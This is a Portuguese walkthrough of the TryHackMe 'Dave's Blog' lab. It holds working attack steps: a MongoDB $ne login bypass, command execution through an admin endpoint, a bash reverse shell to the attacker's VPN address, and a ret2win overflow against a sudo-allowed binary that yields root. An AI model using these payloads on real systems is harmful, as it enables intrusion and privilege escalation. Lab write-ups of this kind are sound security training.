# Dave's Blog

Sala: [Dave's Blog](https://tryhackme.com/room/davesblog) · Challenge · Hard

A cadeia começa em uma consulta NoSQL do login, passa por execução de JavaScript no painel administrativo e termina em um overflow no binário que `dave` pode executar com `sudo`. Inicie somente a Lab Machine; use a Kali local conectada à VPN.

## 1. Login NoSQL e primeira flag

Anote o IP da Lab Machine, confira HTTP e SSH e leia `robots.txt`:

```bash
export ALVO=<IP_DA_LAB_MACHINE>
nmap -Pn -sV -p22,80,3000 "$ALVO"
curl -fsS "http://$ALVO/robots.txt"
```

O caminho `/admin` recebe credenciais como JSON. Em vez de texto simples nos campos, envie objetos com o operador MongoDB `$ne`. Isso faz a condição de login aceitar um usuário cujo nome e senha sejam diferentes do valor de teste:

```bash
curl -i -H 'Content-Type: application/json' \
  --data '{"username":{"$ne":"invalid"},"password":{"$ne":"invalid"}}' \
  "http://$ALVO/admin"
```

Examine o `Set-Cookie` da resposta. O cookie contém um JWT; decodifique **localmente** seu segmento central como Base64 URL-safe. O campo `password` do payload é a primeira flag e também uma credencial de `dave`. O [script de comandos](scripts/davesblog_exec.py) automatiza o login, mostra o payload do JWT e mantém o cookie na mesma sessão:

```bash
python3 scripts/davesblog_exec.py "http://$ALVO" 'id'
```

### Pergunta 1 - Flag 1

Decodifique o segmento central do JWT retornado pelo login NoSQL ou leia o payload mostrado por `davesblog_exec.py`. O campo `password` contém a primeira flag; compare o valor ao JSON decodificado antes de copiá-lo.

Resposta: `THM{Sup...}`

## 2. Flags de usuário, MongoDB e binário

O endpoint `/admin/exec` aceita uma expressão JavaScript. O script auxiliar a envolve em `child_process.execSync`, para executar comandos do sistema e devolver a saída. Leia a flag de usuário, verifique o banco MongoDB local e enumere o binário permitido por `sudo`:

```bash
python3 scripts/davesblog_exec.py "http://$ALVO" 'cat /home/dave/user.txt'
python3 scripts/davesblog_exec.py "http://$ALVO" \
  "mongo --quiet daves-blog --eval 'db.whatcouldthisbes.findOne()'"
python3 scripts/davesblog_exec.py "http://$ALVO" 'sudo -l; strings /uid_checker'
```

`user.txt` responde à flag 2. A coleção `whatcouldthisbes` contém a flag 3. A saída de `strings /uid_checker` contém a flag 4 e revela `gets`, `system` e `/bin/sh`, pistas para a etapa final.

### Pergunta 2 - Flag 2 / User flag

Execute o primeiro comando `davesblog_exec.py` do bloco acima para ler `/home/dave/user.txt`. Confira o caminho e copie a linha inteira retornada.

Resposta: `THM{5fa...}`

### Pergunta 3 - Flag 3

Execute a consulta `db.whatcouldthisbes.findOne()` pelo segundo comando do bloco. Leia a propriedade de flag no documento MongoDB retornado; ela é diferente de `user.txt`.

Resposta: `THM{993...}`

### Pergunta 4 - Flag 4

Use `strings /uid_checker` pelo endpoint de execução e procure a cadeia com formato `THM{...}` entre as strings imprimíveis do binário. Registre essa cadeia antes de prosseguir ao overflow.

Resposta: `THM{run...}`

Para investigar o binário com mais conforto, abra um listener na Kali e use o mesmo endpoint para iniciar uma shell reversa. Execute o comando abaixo em outro terminal enquanto o listener está aberto; substitua o IP pelo endereço da Kali na VPN:

```bash
nc -lvnp 4444
python3 scripts/davesblog_exec.py "http://$ALVO" \
  "bash -c 'bash -i >& /dev/tcp/<IP_DA_KALI_NA_VPN>/4444 0>&1'" --timeout 300
```

A chamada HTTP pode permanecer aberta enquanto a shell está em uso. Confirme `id` na sessão recebida.

## 3. Overflow em `/uid_checker` e flag de root

Como `dave`, confirme `sudo -l`. O binário `/uid_checker` é permitido sem senha. Inspecione seu código com `file`, `nm` e `objdump`: a entrada usa `gets`, e a função `secret` chama `system("/bin/sh")`. Determine o deslocamento até o endereço de retorno com um padrão cíclico e GDB numa cópia do binário. Na versão desta sala, o deslocamento é de 88 bytes; confirme também os endereços de um gadget `ret` e de `secret` na sua cópia.

```bash
file /uid_checker
nm -n /uid_checker | grep ' secret$'
objdump -d /uid_checker | grep -A12 '<secret>:'
sudo -l
```

O [gerador de payload](scripts/davesblog_ret2win.py) grava o padding, um `ret` para alinhar a pilha e o endereço de `secret`. Copie-o para a VM pelo servidor HTTP da Kali ou cole seu conteúdo em `/tmp`. Os valores padrão do script correspondem à versão analisada; ajuste os argumentos se os seus endereços diferirem:

```bash
python3 /tmp/davesblog_ret2win.py --offset 88 \
  --ret 0x40079d --secret 0x4006a7 > /tmp/davesblog.payload
(cat /tmp/davesblog.payload; cat) | sudo /uid_checker
id
cat /root/root.txt
```

O segundo `cat` mantém a entrada da shell aberta. Se a função oculta for alcançada mas a shell não aparecer, revise o alinhamento e o endereço do gadget `ret`. Envie as cinco flags na ordem e encerre a Lab Machine.

### Pergunta 5 - Flag 5 / Root flag

Depois de executar o payload e confirmar `id` como root, leia `cat /root/root.txt`. Copie a flag completa emitida pela shell privilegiada; remova os arquivos temporários e encerre a Lab Machine.

Resposta: `THM{a0a...}`

## Arquivos auxiliares

| Arquivo | Finalidade |
| --- | --- |
| [davesblog_exec.py](scripts/davesblog_exec.py) | Faz o login NoSQL, decodifica o JWT e executa um comando por `/admin/exec`. |
| [davesblog_ret2win.py](scripts/davesblog_ret2win.py) | Gera o payload de retorno para a função `secret` do binário `/uid_checker`. |
